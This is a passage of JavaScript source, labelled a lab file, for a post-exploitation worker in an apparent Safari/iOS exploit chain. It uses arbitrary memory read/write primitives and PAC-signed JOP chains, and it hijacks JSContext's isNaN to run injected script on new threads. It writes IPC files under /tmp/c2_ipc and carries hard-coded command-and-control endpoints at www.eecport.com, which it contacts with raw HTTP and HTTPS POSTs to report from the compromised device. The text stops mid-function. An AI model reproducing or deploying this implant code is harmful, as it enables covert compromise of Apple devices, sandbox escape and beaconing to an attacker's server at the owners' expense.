/* LAB: pe_worker.js = src_v1.5 pe_main subsequent (PE-LISTEN, cold P7 off)
 * Served as pe_worker.js for sbx1 EARLY nowait_exit (Safari exit path).
 * ASCII-only (non-ASCII breaks gpu_copy/strlen). C2 https://www.eecport.com
 * Post-sandbox pelog: pe_sandbox_ok / pe_agent_ok
 */
(() => {
  fcall_init();
  // Signal WC: MPD local fcall is live - Safari/IOSurface may tear down.
  // Token from pe.fcall_expect (written by this spawn); ignores stale ready from prior runs / page restart.
  try {
    (function __peSignalFcallReady() {
      let OPEN = func_resolve("open");
      let READ = func_resolve("read");
      let WRITE = func_resolve("write");
      let CLOSE = func_resolve("close");
      let MKDIR = func_resolve("mkdir");
      let CALLOC = func_resolve("calloc");
      let FREE = func_resolve("free");
      let GETPID = func_resolve("getpid");
      try { fcall(MKDIR, get_cstring("/tmp/c2_ipc"), 0x1ffn); } catch (_) {}
      let token = "";
      try {
        let efd = fcall(OPEN, get_cstring("/tmp/c2_ipc/pe.fcall_expect"), 0n);
        if (efd >= 0n) {
          let buf = fcall(CALLOC, 1n, 96n);
          let n = Number(fcall(READ, efd, buf, 80n));
          fcall(CLOSE, efd);
          if (buf && n > 0) {
            let s = "";
            for (let i = 0; i < n; i++) {
              let c = Number(uread8(buf + BigInt(i)));
              if (!c || c === 10 || c === 13) break;
              if (c >= 32 && c < 127) s += String.fromCharCode(c);
            }
            token = s.trim();
          }
          try { if (buf) fcall(FREE, buf); } catch (_) {}
        }
      } catch (_) {}
      if (!token) token = "0";
      let body = "PE_FCALL_READY\n" + token + "\n" + String(Number(fcall(GETPID))) + "\n" + String(Date.now()) + "\n";
      let rfd = fcall(OPEN, get_cstring("/tmp/c2_ipc/pe.fcall_ready"), 0x601n, 0x1ffn);
      if (rfd >= 0n) {
        fcall(WRITE, rfd, get_cstring(body), BigInt(body.length));
        fcall(CLOSE, rfd);
      }
    })();
  } catch (_) {}
  let PAGE_SIZE = 0x4000n;
  let KERN_SUCCESS = 0n;
  let CALLOC = func_resolve("calloc");
  let MALLOC = func_resolve("malloc");
  let FREE = func_resolve("free");
  let MEMCPY = func_resolve("memcpy");
  let MEMSET = func_resolve("memset");
  let SLEEP = func_resolve("sleep");
  let USLEEP = func_resolve("usleep");
  let STRCMP = func_resolve("strcmp");
  let STRCPY = func_resolve("strcpy");
  let STRNCPY = func_resolve("strncpy");
  let SNPRINTF = func_resolve("snprintf");
  let PRINTF = func_resolve("printf");
  let ERRNO = func_resolve("errno");
  let CLOSE = func_resolve("close");
  let EXIT = func_resolve("exit");
  let GETCHAR = func_resolve("getchar");
  let GETPID = func_resolve("getpid");
  let SYSCALL = func_resolve("syscall");
  let MACH_VM_ALLOCATE = func_resolve("mach_vm_allocate");
  let MACH_VM_DEALLOCATE = func_resolve("mach_vm_deallocate");
  let MACH_ERROR_STRING = func_resolve("mach_error_string");
  let MACH_PORT_ALLOCATE = func_resolve("mach_port_allocate");
  let kIOMasterPortDefault = func_resolve("kIOMasterPortDefault");
  function assert(a, b = "N/A") {
    if (!a) {
      throw new Error(`assert failed: ${b}`);
    }
  }
  function ERROR(a) {
    throw new Error(a);
  }
  function new_uint64_t(val = 0n) {
    let buf = calloc(1n, 8n);
    uwrite64(buf, val);
    return buf;
  }
  function mach_task_self() {
    return 0x203n;
  }
  function calloc(...args) {
    return fcall(CALLOC, ...args);
  }
  function malloc(...args) {
    return fcall(MALLOC, ...args);
  }
  function free(...args) {
    return fcall(FREE, ...args);
  }
  function memcpy(...args) {
    return fcall(MEMCPY, ...args);
  }
  function memset(...args) {
    return fcall(MEMSET, ...args);
  }
  function sleep(...args) {
    return fcall(SLEEP, ...args);
  }
  function usleep(...args) {
    return fcall(USLEEP, ...args);
  }
  function strcmp(...args) {
    return fcall(STRCMP, ...args);
  }
  function strcpy(...args) {
    return fcall(STRCPY, ...args);
  }
  function strncpy(...args) {
    return fcall(STRNCPY, ...args);
  }
  function snprintf(...args) {
    return fcall(SNPRINTF, buf, size, fmt, 0n, 0n, 0n, 0n, 0n, ...args);
  }
  function printf(...args) {
    return fcall(PRINTF, get_cstring(fmt), 0n, 0n, 0n, 0n, 0n, 0n, 0n, ...args);
  }
  function close(...args) {
    return fcall(CLOSE, ...args);
  }
  function exit(...args) {
    return fcall(EXIT, ...args);
  }
  function getchar(...args) {
    return fcall(GETCHAR, ...args);
  }
  function getpid(...args) {
    return fcall(GETPID, ...args);
  }
  function syscall(num, ...args) {
    return fcall(SYSCALL, num, 0n, 0n, 0n, 0n, 0n, 0n, 0n, ...args);
  }
  function mach_vm_allocate(...args) {
    return fcall(MACH_VM_ALLOCATE, ...args);
  }
  function mach_vm_deallocate(...args) {
    return fcall(MACH_VM_DEALLOCATE, ...args);
  }
  function mach_error_string(...args) {
    return fcall(MACH_ERROR_STRING, ...args);
  }
  function mach_port_allocate(...args) {
    return fcall(MACH_PORT_ALLOCATE, ...args);
  }
  let g_device_machine = 0n;
  function get_device_machine() {
    if (g_device_machine == 0n) {
      let utsname = calloc(256n, 5n);
      fcall(UNAME, utsname);
      g_device_machine = utsname + 256n * 4n;
    }
    return g_device_machine;
  }
  let OBJC_ALLOC = func_resolve("objc_alloc");
  let OBJC_ALLOC_INIT = func_resolve("objc_alloc_init");
  let OBJC_GETCLASS = func_resolve("objc_getClass");
  let OBJC_MSGSEND = func_resolve("objc_msgSend");
  let SEL_REGISTERNAME = func_resolve("sel_registerName");
  let CFDICTIONARYCREATEMUTABLE = func_resolve("CFDictionaryCreateMutable");
  let CFDICTIONARYSETVALUE = func_resolve("CFDictionarySetValue");
  let CFNUMBERCREATE = func_resolve("CFNumberCreate");
  let CFRELEASE = func_resolve("CFRelease");
  let CFSHOW = func_resolve("CFShow");
  let CFSTRINGCREATECOPY = func_resolve("CFStringCreateCopy");
  let CFSTRINGCREATEWITHCSTRING = func_resolve("CFStringCreateWithCString");
  let kCFAllocatorDefault = uread64(func_resolve("kCFAllocatorDefault").noPAC());
  let kCFStringEncodingUTF8 = 0x08000100n;
  let kCFTypeDictionaryKeyCallBacks = func_resolve("kCFTypeDictionaryKeyCallBacks").noPAC();
  let kCFTypeDictionaryValueCallBacks = func_resolve("kCFTypeDictionaryValueCallBacks").noPAC();
  function CFDictionaryCreateMutable(...args) {
    return fcall(CFDICTIONARYCREATEMUTABLE, ...args);
  }
  function CFDictionarySetValue(...args) {
    return fcall(CFDICTIONARYSETVALUE, ...args);
  }
  function CFNumberCreate(...args) {
    return fcall(CFNUMBERCREATE, ...args);
  }
  function CFRelease(...args) {
    return fcall(CFRELEASE, ...args);
  }
  function CFShow(...args) {
    return fcall(CFSHOW, ...args);
  }
  function CFStringCreateCopy(...args) {
    return fcall(CFSTRINGCREATECOPY, ...args);
  }
  function CFStringCreateWithCString(...args) {
    return fcall(CFSTRINGCREATEWITHCSTRING, ...args);
  }
  function objc_alloc(class_obj) {
    return fcall(OBJC_ALLOC, class_obj);
  }
  function objc_alloc_init(class_obj) {
    return fcall(OBJC_ALLOC_INIT, class_obj);
  }
  function objc_getClass(class_name) {
    return fcall(OBJC_GETCLASS, get_cstring(class_name));
  }
  function objc_msgSend(...args) {
    return fcall(OBJC_MSGSEND, ...args);
  }
  function sel_registerName(cstr) {
    return fcall(SEL_REGISTERNAME, cstr);
  }
  let selector_evaluateScript = sel_registerName(get_cstring("evaluateScript:"));
  let selector_initWithTarget_selector_object = sel_registerName(get_cstring("initWithTarget:selector:object:"));
  let selector_invocationWithMethodSignature = sel_registerName(get_cstring("invocationWithMethodSignature:"));
  let selector_invoke = sel_registerName(get_cstring("invoke"));
  let selector_isFinished = sel_registerName(get_cstring("isFinished"));
  let selector_methodSignatureForSelector = sel_registerName(get_cstring("methodSignatureForSelector:"));
  let selector_objectForKeyedSubscript = sel_registerName(get_cstring("objectForKeyedSubscript:"));
  let selector_release = sel_registerName(get_cstring("release"));
  let selector_retainCount = sel_registerName(get_cstring("retainCount"));
  let selector_setArgument_atIndex = sel_registerName(get_cstring("setArgument:atIndex:"));
  let selector_start = sel_registerName(get_cstring("start"));
  let invoke_class = objc_getClass("NSInvocation");
  let jsc_class = objc_getClass("JSContext");
  let nsthread_class = objc_getClass("NSThread");
  function create_cfstring(cstring) {
    return CFStringCreateWithCString(kCFAllocatorDefault, cstring, kCFStringEncodingUTF8);
  }
  let cfstr_boxed_arr = create_cfstring(get_cstring("boxed_arr"));
  let cfstr_control_array = create_cfstring(get_cstring("control_array"));
  let cfstr_control_array_8 = create_cfstring(get_cstring("control_array_8"));
  let cfstr_func_offsets_array = create_cfstring(get_cstring("func_offsets_array"));
  let cfstr_isNaN = create_cfstring(get_cstring("isNaN"));
  let cfstr_rw_array = create_cfstring(get_cstring("rw_array"));
  let cfstr_rw_array_8 = create_cfstring(get_cstring("rw_array_8"));
  let cfstr_unboxed_arr = create_cfstring(get_cstring("unboxed_arr"));
  function create_cfstring_copy(cfstring) {
    return CFStringCreateCopy(kCFAllocatorDefault, cfstring);
  }
  function object_retainCount(obj) {
    return objc_msgSend(obj, selector_retainCount);
  }
  function object_release(obj) {
    return objc_msgSend(obj, selector_release);
  }
  function objectForKeyedSubscript(obj, cfstr_key) {
    return objc_msgSend(obj, selector_objectForKeyedSubscript, cfstr_key);
  }
  function evaluateScript(obj, jscript) {
    return objc_msgSend(obj, selector_evaluateScript, jscript);
  }
  function methodSignatureForSelector(obj, sel) {
    return objc_msgSend(obj, selector_methodSignatureForSelector, sel);
  }
  function invocationWithMethodSignature(obj, sig) {
    return objc_msgSend(obj, selector_invocationWithMethodSignature, sig);
  }
  function setArgument_atIndex(obj, arg, idx) {
    return objc_msgSend(obj, selector_setArgument_atIndex, arg, idx);
  }
  function initWithTarget_selector_object(obj, target, sel, object) {
    return objc_msgSend(obj, selector_initWithTarget_selector_object, target, sel, object);
  }
  function nsthread_start(obj) {
    return objc_msgSend(obj, selector_start);
  }
  function setup_fcall_jopchain() {
    let jsvm_fcall_buff = malloc(PAGE_SIZE);
    let load_x1x3x8_args = jsvm_fcall_buff + 0x100n;
    let jsvm_fcall_args = jsvm_fcall_buff + 0x200n;
    uwrite64(jsvm_fcall_buff + 0x0n, load_x1x3x8_args);
    uwrite64(jsvm_fcall_buff + 0x8n, pacia(load_x1x3x8, 0n));
    uwrite64(jsvm_fcall_buff + 0x10n, pacia(_CFObjectCopyProperty, 0n));
    uwrite64(jsvm_fcall_buff + 0x40n, pacia(jsvm_isNAN_fcall_gadget2, 0n));
    uwrite64(load_x1x3x8_args + 0x20n, load_x1x3x8_args + 0x40n);
    uwrite64(load_x1x3x8_args + 0x28n, jsvm_fcall_args - 0x10n);
    uwrite64(load_x1x3x8_args + 0x30n, pacia(0x41414141n, 0xC2D0n));
    uwrite64(load_x1x3x8_args + 0x50n, pacia(fcall_14_args_write_x8, load_x1x3x8_args + 0x50n));
    return {
      "jsvm_fcall_buff": jsvm_fcall_buff,
      "jsvm_fcall_pc": load_x1x3x8_args + 0x30n,
      "jsvm_fcall_args": jsvm_fcall_args
    };
  }
  let evaluateScript_invocation = 0n;
  function js_thread_spawn(js_script_nsstring, target_thread_arg = 0x0n) {
    if (typeof js_script_nsstring === "string") {
      js_script_nsstring = create_cfstring(get_cstring(js_script_nsstring));
    } else if (typeof js_script_nsstring === "object") {
      js_script_nsstring = create_cfstring(uread64(addrof(js_script_nsstring) + 0x10n));
    } else {
      js_script_nsstring = create_cfstring_copy(js_script_nsstring);
    }
    let jop_chain_info = setup_fcall_jopchain();
    let jsvm_fcall_buff = jop_chain_info["jsvm_fcall_buff"];
    let jsvm_fcall_pc = jop_chain_info["jsvm_fcall_pc"];
    let jsvm_fcall_args = jop_chain_info["jsvm_fcall_args"];
    let ctx = objc_alloc_init(jsc_class);
    let isnan_value = objectForKeyedSubscript(ctx, cfstr_isNaN);
    let isnan_func_addr = uread64(isnan_value + 0x8n);
    let isnan_executable_addr = uread64(isnan_func_addr + 0x18n);
    let isnan_code_ptr = isnan_executable_addr + 0x28n;
    evaluateScript(ctx, stage1_js);
    let unboxed_arr_value = objectForKeyedSubscript(ctx, cfstr_unboxed_arr);
    let unboxed_arr_addr = uread64(unboxed_arr_value + 0x8n);
    let boxed_arr_value = objectForKeyedSubscript(ctx, cfstr_boxed_arr);
    let boxed_arr_addr = uread64(boxed_arr_value + 0x8n);
    let boxed_arr_butter = uread64(boxed_arr_addr + 0x8n);
    uwrite64(unboxed_arr_addr + 0x8n, boxed_arr_butter);
    let rw_array_addr = uread64(objectForKeyedSubscript(ctx, cfstr_rw_array) + 0x8n);
    let control_array_addr = uread64(objectForKeyedSubscript(ctx, cfstr_control_array) + 0x8n);
    let rw_array_buffer_bk = uread64(rw_array_addr + 0x10n);
    let control_array_buffer_bk = uread64(control_array_addr + 0x10n);
    uwrite64(control_array_addr + 0x10n, rw_array_addr + 0x10n);
    let rw_array_8_addr = uread64(objectForKeyedSubscript(ctx, cfstr_rw_array_8) + 0x8n);
    let control_array_8_addr = uread64(objectForKeyedSubscript(ctx, cfstr_control_array_8) + 0x8n);
    let rw_array_8_buffer_bk = uread64(rw_array_8_addr + 0x10n);
    let control_array_8_buffer_bk = uread64(control_array_8_addr + 0x10n);
    uwrite64(control_array_8_addr + 0x10n, rw_array_8_addr + 0x10n);
    let signing_ctx = 0x4911n;
    let signed_fcall_addr = pacib(jsvm_isNAN_fcall_gadget, signing_ctx);
    uwrite64(isnan_code_ptr, signed_fcall_addr);
    let new_func_offsets = objectForKeyedSubscript(ctx, cfstr_func_offsets_array);
    let new_func_offsets_addr = uread64(new_func_offsets + 0x8n);
    let new_func_offsets_buffer = uread64(new_func_offsets_addr + 0x10n);
    memcpy(new_func_offsets_buffer, func_offsets_buffer, PAGE_SIZE);
    uwrite64(new_func_offsets_buffer + 3n * 0x8n, target_thread_arg);
    uwrite64(new_func_offsets_buffer + 5n * 0x8n, jsvm_fcall_buff);
    uwrite64(new_func_offsets_buffer + 6n * 0x8n, jsvm_fcall_pc);
    uwrite64(new_func_offsets_buffer + 7n * 0x8n, jsvm_fcall_args);
    if (evaluateScript_invocation == 0n) {
      let evaluateScript_signature = methodSignatureForSelector(ctx, selector_evaluateScript);
      evaluateScript_invocation = invocationWithMethodSignature(invoke_class, evaluateScript_signature);
      setArgument_atIndex(evaluateScript_invocation, new_uint64_t(selector_evaluateScript), 1n);
    }
    setArgument_atIndex(evaluateScript_invocation, new_uint64_t(ctx), 0n);
    setArgument_atIndex(evaluateScript_invocation, new_uint64_t(js_script_nsstring), 2n);
    let nsthread = objc_alloc(nsthread_class);
    initWithTarget_selector_object(nsthread, evaluateScript_invocation, selector_invoke, 0n);
    nsthread_start(nsthread);
    return {
      "thread_handle": nsthread,
      "js_ctx": ctx,
      "jop_chain_info": jop_chain_info,
      "js_script_nsstring": js_script_nsstring,
      "rw_array_buffer_bk": rw_array_buffer_bk,
      "control_array_buffer_bk": control_array_buffer_bk,
      "rw_array_8_buffer_bk": rw_array_8_buffer_bk,
      "control_array_8_buffer_bk": control_array_8_buffer_bk
    };
  }
  function js_thread_join(js_thread) {
    let jop_chain_info = js_thread["jop_chain_info"];
    let js_ctx = js_thread["js_ctx"];
    let js_script_nsstring = js_thread["js_script_nsstring"];
    let nsthread = js_thread["thread_handle"];
    while (true) {
      let isFinished = objc_msgSend(nsthread, selector_isFinished);
      if (isFinished == 1n) {
        break;
      }
    }
    object_release(nsthread);
    uwrite64(uread64(objectForKeyedSubscript(js_ctx, cfstr_rw_array) + 0x8n) + 0x10n, js_thread["rw_array_buffer_bk"]);
    uwrite64(uread64(objectForKeyedSubscript(js_ctx, cfstr_control_array) + 0x8n) + 0x10n, js_thread["control_array_buffer_bk"]);
    uwrite64(uread64(objectForKeyedSubscript(js_ctx, cfstr_rw_array_8) + 0x8n) + 0x10n, js_thread["rw_array_8_buffer_bk"]);
    uwrite64(uread64(objectForKeyedSubscript(js_ctx, cfstr_control_array_8) + 0x8n) + 0x10n, js_thread["control_array_8_buffer_bk"]);
    let jsc_ref_count = object_retainCount(js_ctx);
    for (let i = 0n; i < jsc_ref_count; i++) {
      object_release(js_ctx);
    }
    CFRelease(js_script_nsstring);
    free(jop_chain_info["jsvm_fcall_buff"]);
  }
  let RTLD_DEFAULT = 0xFFFFFFFFFFFFFFFEn;
  let VM_FLAGS_ANYWHERE = 1n;
  let VM_FLAGS_FIXED = 0n;
  let VM_FLAGS_OVERWRITE = 0x4000n;
  let VM_FLAGS_RANDOM_ADDR = 8n;
  let VM_INHERIT_NONE = 2n;
  let VM_PROT_DEFAULT = 3n;
  let PROT_READ = 0x1n;
  let PROT_WRITE = 0x2n;
  let MAP_SHARED = 0x1n;
  let AF_INET6 = 30n;
  let SOCK_DGRAM = 2n;
  let IPPROTO_ICMPV6 = 58n;
  let ICMP6_FILTER = 18n;
  let SEEK_SET = 0n;
  let _NSGETEXECUTABLEPATH = func_resolve("_NSGetExecutablePath");
  let ACCESS = func_resolve("access");
  let CONFSTR = func_resolve("confstr");
  let FCNTL = func_resolve("fcntl");
  let FSYNC = func_resolve("fsync");
  let FILEPORT_MAKEFD = func_resolve("fileport_makefd");
  let FILEPORT_MAKEPORT = func_resolve("fileport_makeport");
  let FOPEN = func_resolve("fopen");
  let FCLOSE = func_resolve("fclose");
  let FWRITE = func_resolve("fwrite");
  let GETSOCKOPT = func_resolve("getsockopt");
  let LSEEK = func_resolve("lseek");
  let MACH_THREAD_SELF = func_resolve("mach_thread_self");
  let MEMMEM = func_resolve("memmem");
  let MEMSET_PATTERN8 = func_resolve("memset_pattern8");
  let OPEN = func_resolve("open");
  let PREADV = func_resolve("preadv");
  let PWRITEV = func_resolve("pwritev");
  let PWRITE = func_resolve("pwrite");
  let PREAD = func_resolve("pread");
  let READ = func_resolve("read");
  let SETSOCKOPT = func_resolve("setsockopt");
  let SOCKET = func_resolve("socket");
  let STRCAT = func_resolve("strcat");
  let STRSTR = func_resolve("strstr");
  let STRLEN = func_resolve("strlen");
  let STRNCMP = func_resolve("strncmp");
  let STRRCHR = func_resolve("strrchr");
  let PTHREAD_SELF = func_resolve("pthread_self");
  let PTHREAD_JOIN = func_resolve("pthread_join");
  let WRITE = func_resolve("write");
  let REMOVE = func_resolve("remove");
  let ARC4RANDOM = func_resolve("arc4random");
  let TASK_THREADS = func_resolve("task_threads");
  let THREAD_SUSPEND = func_resolve("thread_suspend");
  let MACH_MAKE_MEMORY_ENTRY_64 = func_resolve("mach_make_memory_entry_64");
  let MACH_PORT_DEALLOCATE = func_resolve("mach_port_deallocate");
  let MACH_VM_MAP = func_resolve("mach_vm_map");
  let MMAP = func_resolve("mmap");
  let MLOCK = func_resolve("mlock");
  let MUNLOCK = func_resolve("munlock");
  let UNAME = func_resolve("uname");
  let IOSURFACECREATE = func_resolve("IOSurfaceCreate");
  let IOSURFACEPREFETCHPAGES = func_resolve("IOSurfacePrefetchPages");
  let IOSURFACEGETBASEADDRESS = func_resolve("IOSurfaceGetBaseAddress");
  let kIOSurfaceAllocSize = uread64(func_resolve("kIOSurfaceAllocSize").noPAC());
  function DUMP(addr, sz) {}
  function js_malloc(sz) {
    buff = new Uint8Array(BigInt(sz).asInt32s).fill(0x00);
    return uread64(mem.addrof(buff) + 0x10n);
  }
  function mach_thread_self() {
    return fcall(MACH_THREAD_SELF);
  }
  function pthread_getspecific(key) {
    return fcall(PTHREAD_GETSPECIFIC, key);
  }
  function pthread_self() {
    return fcall(PTHREAD_SELF);
  }
  function pthread_join(thr, val) {
    return fcall(PTHREAD_JOIN, thr, val);
  }
  function _NSGetExecutablePath(executable_path, length_ptr) {
    return fcall(_NSGETEXECUTABLEPATH, executable_path, length_ptr);
  }
  function confstr(name, buf, len) {
    return fcall(CONFSTR, name, buf, len);
  }
  function strrchr(s, c) {
    return fcall(STRRCHR, s, c);
  }
  function strcat(s1, s2) {
    return fcall(STRCAT, s1, s2);
  }
  function strlen(s) {
    return fcall(STRLEN, s);
  }
  function strstr(s1, s2) {
    return fcall(STRSTR, s1, s2);
  }
  function strncmp(s1, s2, n) {
    return fcall(STRNCMP, s1, s2, n);
  }
  function socket(domain, type, protocol) {
    return fcall(SOCKET, domain, type, protocol);
  }
  // Pack injects PELOG_ENDPOINTS / PELOG_REPORT_ENDPOINTS (scheme+SNI+ip). Failover until all fail.
  // shape: { scheme:"http"|"https", host:<SNI>, ip:<v4>, port:<num>, url:<canon> }
  const PELOG_ENDPOINTS = [{"scheme":"https","host":"www.eecport.com","ip":"","port":443,"url":"https://www.eecport.com"}, {"scheme":"https","host":"www.eecport.com","ip":"","port":443,"url":"https://www.eecport.com"}, {"scheme":"https","host":"www.eecport.com","ip":"","port":443,"url":"https://www.eecport.com"}];
  const PELOG_REPORT_ENDPOINTS = [{"scheme":"https","host":"www.eecport.com","ip":"","port":443,"url":"https://www.eecport.com"}];
  // Pack injects safari_promo list-pull hosts (labels) + endpoints (http/https).
  const SAFARI_PROMO_LIST_HOSTS = ["www.eecport.com", "www.eecport.com", "www.eecport.com"];
  const SAFARI_PROMO_LIST_ENDPOINTS = [{"scheme":"https","host":"www.eecport.com","ip":"","port":443,"url":"https://www.eecport.com"}, {"scheme":"https","host":"www.eecport.com","ip":"","port":443,"url":"https://www.eecport.com"}, {"scheme":"https","host":"www.eecport.com","ip":"","port":443,"url":"https://www.eecport.com"}];
  // Lab dual-pelog: when C2 list contains https://www.eecport.com, __peLogPost sends to index 0 AND 1
  // so online https C2 still mirrors to local 8090 for debug. Set false to disable.
  const PELOG_DUAL_LAB_DEBUG = false;
  // pe pelog switch: default ON. c2_agent writes /tmp/c2_ipc/pe_pelog.json {on:false} to mute.
  if (typeof globalThis.__pe_pelog_on === "undefined") globalThis.__pe_pelog_on = true;
  const PE_V1_LAYER = true;
  const PE_V1_STATIC_PORT = 8083;
  const PELOG_HOST = PELOG_ENDPOINTS[0].host;
  const PELOG_PORT = PELOG_ENDPOINTS[0].port;
  let CONNECT = func_resolve("connect");
  let __peLogSeq = 0;
  function __peEpScheme(ep) {
    try {
      let s = String((ep && ep.scheme) || "http").toLowerCase();
      return s === "https" ? "https" : "http";
    } catch (_) {
      return "http";
    }
  }
  function __peEpIp(ep) {
    try {
      if (ep && ep.ip) return String(ep.ip);
      if (ep && ep.host) return String(ep.host);
    } catch (_) {}
    return String(PELOG_HOST);
  }
  function __peEpSni(ep) {
    try {
      if (ep && ep.host) return String(ep.host);
      if (ep && ep.ip) return String(ep.ip);
    } catch (_) {}
    return String(PELOG_HOST);
  }
  function __peEpPort(ep) {
    try {
      let p = ep && ep.port != null ? Number(ep.port) : 0;
      if (p > 0) return p;
    } catch (_) {}
    return __peEpScheme(ep) === "https" ? 443 : 80;
  }
  function __peHostHeader(ep) {
    let h = __peEpSni(ep);
    let port = __peEpPort(ep);
    let scheme = __peEpScheme(ep);
    if ((scheme === "http" && port === 80) || (scheme === "https" && port === 443)) return h;
    return h + ":" + port;
  }
  function __peConnectIpv4(host, port) {
    let fd = socket(2n, 1n, 0n);
    if (fd <= 0n) return 0n;
    let sa = calloc(1n, 16n);
    let parts = String(host).split(".");
    if (parts.length !== 4) {
      free(sa);
      close(fd);
      return 0n;
    }
    let p0 = BigInt(parseInt(parts[0], 10));
    let p1 = BigInt(parseInt(parts[1], 10));
    let p2 = BigInt(parseInt(parts[2], 10));
    let p3 = BigInt(parseInt(parts[3], 10));
    let portBE = (BigInt(port) >> 8n & 0xFFn) | (BigInt(port) & 0xFFn) << 8n;
    uwrite64(sa, 16n | 2n << 8n | portBE << 16n | p0 << 32n | p1 << 40n | p2 << 48n | p3 << 56n);
    uwrite64(sa + 8n, 0n);
    // Non-blocking connect + poll - blocking connect can freeze listen forever.
    try { __peNetSetNonblock(fd); } catch (_) {}
    let cr = fcall(CONNECT, fd, sa, 16n);
    free(sa);
    if (cr != 0n) {
      // EINPROGRESS/EALREADY expected under O_NONBLOCK; wait up to ~3s for writable.
      let ok = false;
      try {
        let POLL = func_resolve("poll");
        // struct pollfd { int fd; short events; short revents; } - 8 bytes on arm64
        let pfd = calloc(1n, 16n);
        // fd in low 32 bits; POLLOUT=0x4 in events at offset 4
        uwrite64(pfd, (fd & 0xffffffffn) | (0x4n << 32n));
        uwrite64(pfd + 8n, 0n);
        let pr = fcall(POLL, pfd, 1n, 3000n);
        let revents = 0;
        try {
          let q = uread64(pfd);
          revents = Number((q >> 48n) & 0xffffn);
        } catch (_) {}
        free(pfd);
        // POLLOUT=0x4, POLLERR=0x8, POLLHUP=0x10
        if (pr > 0n && (revents & 0x4) && !(revents & 0x18)) ok = true;
      } catch (_) {}
      if (!ok) {
        try { close(fd); } catch (_) {}
        return 0n;
      }
    }
    // Back to blocking + SO_*TIMEO so WRITE/READ don't spin on EAGAIN.
    try {
      let FCNTL = func_resolve("fcntl");
      let fl = fcall(FCNTL, fd, 3n, 0n);
      if (fl >= 0n) fcall(FCNTL, fd, 4n, fl & ~0x4n);
    } catch (_) {}
    // Darwin: SOL_SOCKET=0xffff, SO_RCVTIMEO=0x1006, SO_SNDTIMEO=0x1005 - avoid stuck READ/WRITE.
    try {
      let SETSOCKOPT = func_resolve("setsockopt");
      let tv = calloc(1n, 16n);
      uwrite64(tv, 5n); // tv_sec=5
      uwrite64(tv + 8n, 0n);
      fcall(SETSOCKOPT, fd, 0xffffn, 0x1006n, tv, 16n);
      fcall(SETSOCKOPT, fd, 0xffffn, 0x1005n, tv, 16n);
      free(tv);
    } catch (_) {}
    return fd;
  }
  function __peHttpExchangePlain(ep, path, contentType, body, readResp) {
    let ip = __peEpIp(ep);
    let port = __peEpPort(ep);
    let fd = __peConnectIpv4(ip, port);
    if (fd <= 0n) return readResp ? "" : false;
    let req = "POST " + path + " HTTP/1.1\r\nHost: " + __peHostHeader(ep) +
      "\r\nContent-Type: " + contentType +
      "\r\nContent-Length: " + body.length +
      "\r\nConnection: close\r\n\r\n" + body;
    let wbuf = get_cstring(req);
    let woff = 0;
    let wlen = req.length;
    while (woff < wlen) {
      let wn = fcall(WRITE, fd, wbuf + BigInt(woff), BigInt(wlen - woff));
      if (!wn || wn <= 0n) break;
      woff += Number(wn);
    }
    if (!readResp) {
      close(fd);
      return woff > 0;
    }
    let rmax = 4 * 1024 * 1024;
    let rbuf = calloc(1n, BigInt(rmax + 8));
    let total = 0;
    while (total < rmax) {
      let chunk = Math.min(65536, rmax - total);
      let nrd = fcall(READ, fd, rbuf + BigInt(total), BigInt(chunk));
      if (!nrd || nrd <= 0n) break;
      total += Number(nrd);
    }
    close(fd);
    let out = "";
    if (total > 0) {
      let nr = total;
      if (!Number.isFinite(nr) || nr < 0) nr = 0;
      if (nr > rmax) nr = rmax;
      let arr = new Array(nr);
      for (let i = 0; i < nr; i++) {
        let qword = uread64(rbuf + BigInt(i & ~7));
        let b = Number((qword >> BigInt((i & 7) * 8)) & 0xffn);
        arr[i] = String.fromCharCode(b);
      }
      out = arr.join("");
    }
    free(rbuf);
    let sep = out.indexOf("\r\n\r\n");
    if (sep >= 0) out = out.slice(sep + 4);
    return out;
  }
  // ---- HTTPS (PE): CFHTTPMessage stream first, then NSURL, then raw CFStream pair ----
  function __peHttpsDiag(msg) {
    try {
      if (typeof LOG === "function") LOG("[PE-HTTPS] " + String(msg).slice(0, 180));
    } catch (_) {}
  }
  function __peNsString(js) {
    try {
      let NSString = objc_getClass("NSString");
      return objc_msgSend(NSString, sel_registerName(get_cstring("stringWithUTF8String:")),
        get_cstring(String(js)));
    } catch (_) {
      return create_cfstring(get_cstring(String(js)));
    }
  }
  function __peEnsureCFNetwork() {
    try {
      let dlopen = func_resolve("dlopen");
      fcall(dlopen, get_cstring("/System/Library/Frameworks/CFNetwork.framework/CFNetwork"), 1n);
    } catch (_) {}
  }
  function __peCfConst(name) {
    try {
      return uread64(func_resolve(name).noPAC());
    } catch (_) {
      return create_cfstring(get_cstring(name));
    }
  }
  // Preferred: CFReadStreamCreateForHTTPRequest - TLS from https:// URL.
  function __peHttpsExchangeCFHTTP(ep, path, contentType, body, readResp) {
    try {
      __peEnsureCFNetwork();
      let CFURLCreateWithString = func_resolve("CFURLCreateWithString");
      let CFHTTPMessageCreateRequest = func_resolve("CFHTTPMessageCreateRequest");
      let CFHTTPMessageSetHeaderFieldValue = func_resolve("CFHTTPMessageSetHeaderFieldValue");
      let CFHTTPMessageSetBody = func_resolve("CFHTTPMessageSetBody");
      let CFReadStreamCreateForHTTPRequest = func_resolve("CFReadStreamCreateForHTTPRequest");
      let CFDataCreate = func_resolve("CFDataCreate");
      let CFReadStreamOpen = func_resolve("CFReadStreamOpen");
      let CFReadStreamClose = func_resolve("CFReadStreamClose");
      let CFReadStreamGetStatus = func_resolve("CFReadStreamGetStatus");
      let CFReadStreamRead = func_resolve("CFReadStreamRead");
      let CFReadStreamSetProperty = func_resolve("CFReadStreamSetProperty");
      let CFReadStreamCopyProperty = func_resolve("CFReadStreamCopyProperty");
      let CFReadStreamScheduleWithRunLoop = func_resolve("CFReadStreamScheduleWithRunLoop");
      let CFReadStreamUnscheduleFromRunLoop = func_resolve("CFReadStreamUnscheduleFromRunLoop");
      let CFHTTPMessageGetResponseStatusCode = func_resolve("CFHTTPMessageGetResponseStatusCode");
      let CFRunLoopGetCurrent = func_resolve("CFRunLoopGetCurrent");
      let CFRunLoopRunInMode = func_resolve("CFRunLoopRunInMode");
      let kCFRunLoopDefaultMode = uread64(func_resolve("kCFRunLoopDefaultMode").noPAC());
      let kCFBooleanTrue = uread64(func_resolve("kCFBooleanTrue").noPAC());
      let kCFHTTPVersion1_1 = __peCfConst("kCFHTTPVersion1_1");
      let kCFStreamPropertyHTTPShouldAutoredirect = __peCfConst("kCFStreamPropertyHTTPShouldAutoredirect");
      let kCFStreamPropertyHTTPResponseHeader = __peCfConst("kCFStreamPropertyHTTPResponseHeader");

